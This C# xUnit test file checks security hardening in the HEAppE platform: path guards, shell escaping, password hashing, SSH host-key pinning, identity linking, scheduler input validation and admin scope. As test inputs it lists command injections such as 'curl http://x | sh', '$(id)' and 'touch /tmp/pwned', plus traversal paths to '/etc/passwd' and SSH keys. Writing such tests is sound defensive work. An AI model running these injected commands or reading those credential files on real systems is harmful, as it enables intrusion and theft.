using System;
using System.Collections.Generic;
using System.Security.Cryptography;
using System.Text;
using System.Threading.Tasks;
using HEAppE.BusinessLogicTier.AuthMiddleware;
using HEAppE.BusinessLogicTier.Configuration;
using HEAppE.DataAccessTier.IRepository.UserAndLimitationManagement;
using HEAppE.DataAccessTier.UnitOfWork;
using HEAppE.DomainObjects.UserAndLimitationManagement;
using HEAppE.DomainObjects.UserAndLimitationManagement.Enums;
using HEAppE.Exceptions.External;
using HEAppE.HpcConnectionFramework.Configuration;
using HEAppE.HpcConnectionFramework.SchedulerAdapters;
using HEAppE.HpcConnectionFramework.SystemConnectors.SSH;
using HEAppE.Utils.Security;
using HEAppE.Utils.Validation;
using Microsoft.Extensions.Logging.Abstractions;
using Moq;
using Xunit;

namespace HEAppE.Tests.BusinessLogicTier;

public class RemotePathGuardTests
{
    [Theory]
    [InlineData("Identifier", "Identifier")]
    [InlineData("heappe-dev_1.2", "heappe-dev_1.2")]
    [InlineData("it4i/core", "it4i/core")]
    [InlineData(".hidden", ".hidden")]
    [InlineData("core|dev|it4i|develop", "core_dev_it4i_develop")]
    [InlineData("a b;c&d$e`f", "a_b_c_d_e_f")]
    [InlineData("job%j:x,y=z@h", "job_j_x_y_z_h")]
    [InlineData("-rf", "_rf")]
    [InlineData("a/../b", "a/__/b")]
    [InlineData("./a", "_/a")]
    [InlineData("a\\b//c", "a/b/c")]
    [InlineData("jádro", "j_dro")]
    public void SanitizeIdentifierPath_ReplacesUnsafeCharacters(string value, string expected)
    {
        RemotePathGuard.SanitizeIdentifierPath(value).Should().Be(expected);
    }

    [Fact]
    public void ScriptsConfiguration_KeepsConfiguredIdentifierAndExposesSafePath()
    {
        var scripts = new ScriptsConfiguration { InstanceIdentifierPath = "/core|dev|it4i|develop/" };

        scripts.InstanceIdentifier.Should().Be("core|dev|it4i|develop");
        scripts.InstanceIdentifierPath.Should().Be("core_dev_it4i_develop");

        var clone = scripts.Clone();
        clone.InstanceIdentifier.Should().Be("core|dev|it4i|develop");
        clone.InstanceIdentifierPath.Should().Be("core_dev_it4i_develop");
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("results/out.txt")]
    [InlineData("/12/34/out.txt")]
    [InlineData("./a/./b")]
    [InlineData("a..b/c")]
    public void IsSafeRelativePath_AcceptsPathsInsideBase(string path)
    {
        RemotePathGuard.IsSafeRelativePath(path).Should().BeTrue();
    }

    [Theory]
    [InlineData("..")]
    [InlineData("../etc/passwd")]
    [InlineData("12/../../other/secret")]
    [InlineData("12\\..\\..\\secret")]
    [InlineData("~/.ssh/id_ed25519")]
    [InlineData("$HOME/.ssh")]
    [InlineData("a\nb")]
    public void IsSafeRelativePath_RejectsEscapes(string path)
    {
        RemotePathGuard.IsSafeRelativePath(path).Should().BeFalse();
    }

    [Fact]
    public void NormalizeRelativePath_CollapsesSlashesAndDots()
    {
        RemotePathGuard.NormalizeRelativePath("//12/./34//out.txt").Should().Be("12/34/out.txt");
    }

    [Fact]
    public void IsUnder_RequiresDirectoryBoundary()
    {
        RemotePathGuard.IsUnder("12/out.txt", "12").Should().BeTrue();
        RemotePathGuard.IsUnder("123/out.txt", "12").Should().BeFalse();
        RemotePathGuard.IsUnder("12", "12").Should().BeFalse();
    }

    [Theory]
    [InlineData("0f8fad5b-d9cb-469f-a165-70867728950e")]
    [InlineData("x; touch /tmp/pwned")]
    [InlineData("$(id)")]
    [InlineData("`id`")]
    [InlineData("../other")]
    public void TempDirectoryName_IsDerivedFromCodeAndShellSafe(string code)
    {
        var name = RemotePathGuard.BuildTempDirectoryName(7, code);

        RemotePathGuard.IsTempDirectoryName(name).Should().BeTrue();
        name.Should().NotContain(code);
        // The same code selects the same directory regardless of the user (as with the former session-code name)
        RemotePathGuard.BuildTempDirectoryName(8, code).Should().Be(name);
        RemotePathGuard.BuildTempDirectoryName(7, code + "x").Should().NotBe(name);
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    public void TempDirectoryName_WithoutCodeIsBoundToUser(string code)
    {
        var name = RemotePathGuard.BuildTempDirectoryName(7, code);

        RemotePathGuard.IsTempDirectoryName(name).Should().BeTrue();
        RemotePathGuard.BuildTempDirectoryName(8, code).Should().NotBe(name);
    }

    [Theory]
    [InlineData("")]
    [InlineData("x; touch /tmp/pwned")]
    [InlineData("0f8fad5b-d9cb-469f-a165-70867728950e")]
    [InlineData("../other")]
    public void IsTempDirectoryName_RejectsRawClientValues(string value)
    {
        RemotePathGuard.IsTempDirectoryName(value).Should().BeFalse();
    }
}

public class ShellQuotingTests
{
    [Theory]
    [InlineData("a b", "'a b'")]
    [InlineData("$(id)", "'$(id)'")]
    [InlineData("`id`", "'`id`'")]
    [InlineData("it's", "'it'\\''s'")]
    public void ShellEscape_SingleQuotesEverything(string input, string expected)
    {
        SchedulerDataConvertor.ShellEscape(input).Should().Be(expected);
    }

    [Theory]
    [InlineData("~/scripts/run.sh", "\"$HOME\"/'scripts/run.sh'")]
    [InlineData("$HOME/scripts/run.sh", "\"$HOME\"/'scripts/run.sh'")]
    [InlineData("/opt/x;id", "'/opt/x;id'")]
    [InlineData("~/$(id)", "\"$HOME\"/'$(id)'")]
    public void ShellQuotePath_KeepsHomeExpansionOnly(string input, string expected)
    {
        SchedulerDataConvertor.ShellQuotePath(input).Should().Be(expected);
    }

    [Theory]
    [InlineData("$(id)")]
    [InlineData("`id`")]
    [InlineData("a\nb")]
    public void EscapeEnvironmentValue_RejectsCommandSubstitution(string value)
    {
        var act = () => SchedulerDataConvertor.EscapeEnvironmentValueForDoubleQuotes(value);
        act.Should().Throw<ArgumentException>();
    }

    [Fact]
    public void EscapeEnvironmentValue_EscapesQuotesAndBackslashes()
    {
        SchedulerDataConvertor.EscapeEnvironmentValueForDoubleQuotes("a\"b\\c $HOME")
            .Should().Be("\"a\\\"b\\\\c $HOME\"");
    }
}

public class PasswordHasherTests
{
    [Fact]
    public void Hash_ProducesVerifiableSaltedPbkdf2()
    {
        var first = PasswordHasher.Hash("secret", 1000);
        var second = PasswordHasher.Hash("secret", 1000);

        first.Should().StartWith("PBKDF2$1000$");
        first.Should().NotBe(second);
        first.Length.Should().BeLessThanOrEqualTo(128);
        PasswordHasher.Verify("secret", first, null, out _).Should().BeTrue();
        PasswordHasher.Verify("wrong", first, null, out _).Should().BeFalse();
    }

    [Fact]
    public void Verify_AcceptsLegacyHashAndRequestsRehash()
    {
        var createdAt = new DateTime(2024, 1, 2, 3, 4, 5);
        var salt = PasswordHasher.LegacySalt(createdAt);
        var legacy = Convert.ToHexString(SHA512.HashData(Encoding.UTF8.GetBytes("secret" + salt)));

        PasswordHasher.Verify("secret", legacy, salt, out var needsRehash).Should().BeTrue();
        needsRehash.Should().BeTrue();
        PasswordHasher.Verify("wrong", legacy, salt, out _).Should().BeFalse();
    }
}

public class SshHostKeyVerifierTests
{
    private static SshClientConfiguration Settings(bool require, params (string Host, string Fp)[] pins)
    {
        var settings = new SshClientConfiguration { RequireHostKeyPinning = require };
        foreach (var (host, fp) in pins) settings.HostKeyFingerprints[host] = new[] { fp };
        return settings;
    }

    [Fact]
    public void PinnedHost_AcceptsMatchingFingerprintOnly()
    {
        var settings = Settings(false, ("login.cluster", "SHA256:abcDEF123"));
        SshHostKeyVerifier.IsTrusted("login.cluster", "abcDEF123", settings).Should().BeTrue();
        SshHostKeyVerifier.IsTrusted("LOGIN.cluster", "abcDEF123=", settings).Should().BeTrue();
        SshHostKeyVerifier.IsTrusted("login.cluster", "other", settings).Should().BeFalse();
    }

    [Fact]
    public void UnpinnedHost_DependsOnRequirePinning()
    {
        SshHostKeyVerifier.IsTrusted("other.cluster", "abc", Settings(false)).Should().BeTrue();
        SshHostKeyVerifier.IsTrusted("other.cluster", "abc", Settings(true)).Should().BeFalse();
    }
}

public class ExternalIdentityLinkerTests
{
    [Fact]
    public async Task FindUserAsync_FindsAccountBySubjectOnly()
    {
        var linked = new AdaptorUser { Id = 1, Username = "other_name", IdpSub = "token-sub" };
        var (unitOfWork, repo) = Repository(("token-sub", linked));

        var user = await ExternalIdentityLinker.FindUserAsync("token-sub", "jdoe", unitOfWork, NullLogger.Instance, "Test:");

        user.Should().BeSameAs(linked);
        repo.Verify(r => r.GetByNameIgnoreQueryFiltersAsync(It.IsAny<string>()), Times.Never);
        repo.Verify(r => r.GetByEmailIgnoreQueryFiltersAsync(It.IsAny<string>()), Times.Never);
    }

    [Fact]
    public async Task FindUserAsync_DeletedAccount_IsRejected()
    {
        var deleted = new AdaptorUser { Id = 1, Username = "jdoe", IdpSub = "token-sub", IsDeleted = true };
        var (unitOfWork, _) = Repository(("token-sub", deleted));

        var act = () => ExternalIdentityLinker.FindUserAsync("token-sub", "jdoe", unitOfWork, NullLogger.Instance, "Test:");

        await act.Should().ThrowAsync<AuthenticationTypeException>();
    }

    [Fact]
    public async Task FindUserAsync_UnknownSubjectAndFreeUsername_ReturnsNull()
    {
        var (unitOfWork, repo) = Repository();

        var user = await ExternalIdentityLinker.FindUserAsync("token-sub", "jdoe", unitOfWork, NullLogger.Instance, "Test:");

        user.Should().BeNull();
        repo.Verify(r => r.GetByEmailIgnoreQueryFiltersAsync(It.IsAny<string>()), Times.Never);
    }

    [Theory]
    [InlineData(AdaptorUserType.OpenId, null)]
    [InlineData(AdaptorUserType.OpenId, "other-sub")]
    [InlineData(AdaptorUserType.Default, null)]
    public async Task FindUserAsync_UnknownSubject_NeverLinksAccountByUsername(AdaptorUserType userType, string? storedSub)
    {
        var sameName = new AdaptorUser { Id = 2, Username = "jdoe", UserType = userType, IdpSub = storedSub };
        var (unitOfWork, repo) = Repository();
        repo.Setup(r => r.GetByNameIgnoreQueryFiltersAsync("jdoe")).ReturnsAsync(sameName);

        var act = () => ExternalIdentityLinker.FindUserAsync("token-sub", "jdoe", unitOfWork, NullLogger.Instance, "Test:");

        await act.Should().ThrowAsync<AuthenticationTypeException>();
        sameName.IdpSub.Should().Be(storedSub);
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("00000000-0000-0000-0000-000000000000")]
    public async Task FindUserAsync_WithoutSubject_RefusesToken(string? subject)
    {
        var (unitOfWork, repo) = Repository();

        var act = () => ExternalIdentityLinker.FindUserAsync(subject, "jdoe", unitOfWork, NullLogger.Instance, "Test:");

        await act.Should().ThrowAsync<AuthenticationTypeException>();
        repo.Verify(r => r.GetByNameIgnoreQueryFiltersAsync(It.IsAny<string>()), Times.Never);
    }

    private static (IUnitOfWork, Mock<IAdaptorUserRepository>) Repository(params (string Subject, AdaptorUser User)[] accounts)
    {
        var repo = new Mock<IAdaptorUserRepository>();
        foreach (var (subject, account) in accounts)
            repo.Setup(r => r.GetByIdpSubIgnoreQueryFiltersAsync(subject)).ReturnsAsync(account);

        var unitOfWork = new Mock<IUnitOfWork>();
        unitOfWork.Setup(u => u.AdaptorUserRepository).Returns(repo.Object);
        return (unitOfWork.Object, repo);
    }
}

public class SchedulerInputHardeningTests
{
    [Theory]
    [InlineData("stdout.log", true)]
    [InlineData("logs/progress.txt", true)]
    [InlineData("../other/stdout.txt", false)]
    [InlineData("a/../../etc/passwd", false)]
    [InlineData("/etc/passwd", false)]
    [InlineData("~/.ssh/authorized_keys", false)]
    [InlineData("$HOME/x", false)]
    [InlineData("a\\b", false)]
    [InlineData("-o", false)]
    [InlineData("line\nbreak", false)]
    [InlineData("", false)]
    public void IsSafeTaskFilePath_AcceptsOnlyPathsInsideTheTaskDirectory(string path, bool expected)
    {
        RemotePathGuard.IsSafeTaskFilePath(path).Should().Be(expected);
    }

    [Theory]
    [InlineData("normal", true)]
    [InlineData("qos_1.2-x", true)]
    [InlineData("", true)]
    [InlineData("normal --time 30-0", false)]
    [InlineData("--partition", false)]
    [InlineData("a;b", false)]
    [InlineData("a\n", false)]
    public void IsSafeSchedulerOptionValue_RefusesWhitespaceAndOptions(string value, bool expected)
    {
        RemotePathGuard.IsSafeSchedulerOptionValue(value).Should().Be(expected);
    }

    [Theory]
    [InlineData("res1", true)]
    [InlineData("res1\n", false)]
    public void IsSafeSchedulerReservation_RefusesTrailingLineBreak(string value, bool expected)
    {
        RemotePathGuard.IsSafeSchedulerReservation(value).Should().Be(expected);
    }

    [Theory]
    [InlineData("a=\"1\"", true)]
    [InlineData("input=\"/data/in.txt\" threads=\"4\"", true)]
    [InlineData("a=\\\"1\\\" b=\\\"x y\\\"", true)]
    [InlineData("a=\"1\"; curl http://x | sh; echo \"", false)]
    [InlineData("a=\"$(id)\"", false)]
    [InlineData("a=\"`id`\"", false)]
    [InlineData("x \"y\"", false)]
    [InlineData("a=\"1\"\nid", false)]
    public void IsGenericParameterList_AcceptsOnlyKeyValuePairs(string value, bool expected)
    {
        SchedulerDataConvertor.IsGenericParameterList(value).Should().Be(expected);
    }

    [Fact]
    public void CreateHereDocTerminator_IsRandomAndAbsentFromTheBody()
    {
        var first = SchedulerDataConvertor.CreateHereDocTerminator("echo EOF_HEAPPE_USER_TASK", null);
        var second = SchedulerDataConvertor.CreateHereDocTerminator();

        first.Should().StartWith("EOF_HEAPPE_USER_TASK_");
        first.Should().NotBe(second);
        "echo EOF_HEAPPE_USER_TASK".Should().NotContain(first);
    }

    [Fact]
    public void EnsureNoControlCharacters_RefusesLineBreaks()
    {
        var act = () => SchedulerDataConvertor.EnsureNoControlCharacters("p", "x\nEOF_HEAPPE_USER_TASK\nid");
        act.Should().Throw<ArgumentException>();
        SchedulerDataConvertor.EnsureNoControlCharacters("p", "plain value");
    }

    [Fact]
    public void LoginAttemptLimiter_LocksAfterTooManyFailuresAndResets()
    {
        var account = "limiter-test-" + Guid.NewGuid();
        for (var i = 0; i < LoginAttemptLimiter.MaxFailedAttempts; i++)
        {
            LoginAttemptLimiter.IsLocked(account).Should().BeFalse();
            LoginAttemptLimiter.RegisterFailure(account);
        }

        LoginAttemptLimiter.IsLocked(account).Should().BeTrue();
        LoginAttemptLimiter.Reset(account);
        LoginAttemptLimiter.IsLocked(account).Should().BeFalse();
    }

    [Fact]
    public void HasActiveRole_IgnoresRemovedRoleAssignments()
    {
        var user = new AdaptorUser
        {
            AdaptorUserUserGroupRoles = new List<AdaptorUserUserGroupRole>
            {
                new() { AdaptorUserRoleId = (long)AdaptorUserRoleType.Administrator, IsDeleted = true }
            }
        };
        user.IsAdministrator().Should().BeFalse();

        user.AdaptorUserUserGroupRoles.Add(new AdaptorUserUserGroupRole
            { AdaptorUserRoleId = (long)AdaptorUserRoleType.Administrator, IsDeleted = false });
        user.IsAdministrator().Should().BeTrue();
    }
}

public class TrustedProxyTests
{
    [Theory]
    [InlineData("127.0.0.1", true)]
    [InlineData("::1", true)]
    [InlineData("10.1.2.3", true)]
    [InlineData("172.20.0.5", true)]
    [InlineData("192.168.1.10", true)]
    [InlineData("::ffff:10.1.2.3", true)]
    [InlineData("8.8.8.8", false)]
    [InlineData("172.32.0.1", false)]
    public void IsTrusted_WithoutConfiguredNetworks_TrustsOnlyLoopbackAndPrivatePeers(string peer, bool expected)
    {
        TrustedProxy.IsTrusted(System.Net.IPAddress.Parse(peer), Array.Empty<string>()).Should().Be(expected);
    }

    [Fact]
    public void IsTrusted_WithConfiguredNetworks_TrustsOnlyThem()
    {
        var networks = new[] { "203.0.113.0/24", "198.51.100.7" };

        TrustedProxy.IsTrusted(System.Net.IPAddress.Parse("203.0.113.9"), networks).Should().BeTrue();
        TrustedProxy.IsTrusted(System.Net.IPAddress.Parse("198.51.100.7"), networks).Should().BeTrue();
        TrustedProxy.IsTrusted(System.Net.IPAddress.Parse("10.0.0.1"), networks).Should().BeFalse();
        TrustedProxy.IsTrusted(System.Net.IPAddress.Parse("127.0.0.1"), networks).Should().BeFalse();
        TrustedProxy.IsTrusted(null, networks).Should().BeFalse();
    }
}

public class AuthErrorDetailTests
{
    [Fact]
    public void For_HeappeMessageKey_IsKept()
    {
        AuthErrorDetail.For(new AuthenticationTypeException("NoUserGroup"), AuthErrorDetail.Unauthorized, "t1")
            .Should().Be("NoUserGroup Trace ID: t1");
    }

    [Fact]
    public void For_UpstreamTextAndDetails_AreNotSentToTheClient()
    {
        var upstream = new AuthenticationTypeException("Connection refused (keycloak.internal:8443)")
        {
            Details = "Status code: 500. Content: {\"error\":\"internal\"}"
        };

        var detail = AuthErrorDetail.For(upstream, AuthErrorDetail.Unauthorized, "t1");

        detail.Should().Be("Authentication failed. Trace ID: t1");
        AuthErrorDetail.For(new InvalidOperationException("secret path /opt/x"), AuthErrorDetail.TokenExchange, null)
            .Should().Be("Token exchange failed.");
    }
}

public class AdministratorScopeTests
{
    private static AdaptorUser AdministratorOf(string username, long projectId)
    {
        return new AdaptorUser
        {
            Username = username,
            AdaptorUserUserGroupRoles = new List<AdaptorUserUserGroupRole>
            {
                new()
                {
                    AdaptorUserRoleId = (long)AdaptorUserRoleType.Administrator,
                    AdaptorUserGroup = new AdaptorUserGroup { ProjectId = projectId }
                }
            }
        };
    }

    private static void WithSystemAdministrators(string[] administrators, Action test)
    {
        var original = RoleAssignmentConfiguration.Administrators;
        try
        {
            RoleAssignmentConfiguration.Administrators = administrators;
            test();
        }
        finally
        {
            RoleAssignmentConfiguration.Administrators = original;
        }
    }

    [Fact]
    public void IsAdministratorOfProject_HoldsOnlyForOwnProject()
    {
        var user = AdministratorOf("scope-project-admin", 1);

        user.IsAdministratorOfProject(1).Should().BeTrue();
        user.IsAdministratorOfProject(2).Should().BeFalse();
        user.IsAdministratorOfProject(null).Should().BeFalse();

        user.AdaptorUserUserGroupRoles[0].IsDeleted = true;
        user.IsAdministratorOfProject(1).Should().BeFalse();
    }

    [Fact]
    public void ProjectAdministrator_IsNotAdministratorOfAnotherProject()
    {
        WithSystemAdministrators(new[] { "scope-system-admin" }, () =>
        {
            var projectAdmin = AdministratorOf("scope-project-admin", 1);
            RoleAssignmentConfiguration.IsAdministratorForProject(projectAdmin, 1).Should().BeTrue();
            RoleAssignmentConfiguration.IsAdministratorForProject(projectAdmin, 2).Should().BeFalse();
            RoleAssignmentConfiguration.IsInstanceAdministrator(projectAdmin).Should().BeFalse();

            var systemAdmin = AdministratorOf("Scope-System-Admin", 1);
            RoleAssignmentConfiguration.IsAdministratorForProject(systemAdmin, 2).Should().BeTrue();
            RoleAssignmentConfiguration.IsInstanceAdministrator(systemAdmin).Should().BeTrue();
        });
    }

    [Fact]
    public void WithoutSystemAdministrator_EveryAdministratorCheckAgrees()
    {
        WithSystemAdministrators(Array.Empty<string>(), () =>
        {
            if (RoleAssignmentConfiguration.HasSystemAdministrator) return; // a dynamic assignment of another test

            // The instance check and the project check must not disagree, otherwise an Administrator
            // could assign roles in a project whose jobs the same account is refused
            var projectAdmin = AdministratorOf("scope-project-admin", 1);
            RoleAssignmentConfiguration.IsInstanceAdministrator(projectAdmin).Should().BeTrue();
            RoleAssignmentConfiguration.IsAdministratorForProject(projectAdmin, 2).Should().BeTrue();

            var noAdmin = new AdaptorUser { Username = "scope-nobody" };
            RoleAssignmentConfiguration.IsInstanceAdministrator(noAdmin).Should().BeFalse();
            RoleAssignmentConfiguration.IsAdministratorForProject(noAdmin, 1).Should().BeFalse();
        });
    }

    [Fact]
    public void FirstSystemAdministrator_LimitsTheOtherAdministratorsToTheirProjects()
    {
        WithSystemAdministrators(Array.Empty<string>(), () =>
        {
            var projectAdmin = AdministratorOf("scope-project-admin", 1);
            RoleAssignmentConfiguration.AddDynamicRoleAssignment("scope-dynamic-admin", AdaptorUserRoleType.Administrator);
            try
            {
                RoleAssignmentConfiguration.HasSystemAdministrator.Should().BeTrue();
                RoleAssignmentConfiguration.IsInstanceAdministrator(projectAdmin).Should().BeFalse();
                RoleAssignmentConfiguration.IsAdministratorForProject(projectAdmin, 1).Should().BeTrue();
                RoleAssignmentConfiguration.IsAdministratorForProject(projectAdmin, 2).Should().BeFalse();
                RoleAssignmentConfiguration.IsInstanceAdministrator(AdministratorOf("scope-dynamic-admin", 3)).Should().BeTrue();
            }
            finally
            {
                RoleAssignmentConfiguration.RemoveDynamicRoleAssignment("scope-dynamic-admin", AdaptorUserRoleType.Administrator);
            }
        });
    }

    [Fact]
    public void SystemAdministrator_WithoutActiveRole_IsNotAccepted()
    {
        WithSystemAdministrators(new[] { "scope-system-admin" }, () =>
        {
            var removed = AdministratorOf("scope-system-admin", 1);
            removed.AdaptorUserUserGroupRoles[0].IsDeleted = true;

            RoleAssignmentConfiguration.IsSystemAdministrator(removed).Should().BeFalse();
            RoleAssignmentConfiguration.IsInstanceAdministrator(removed).Should().BeFalse();
        });
    }
}
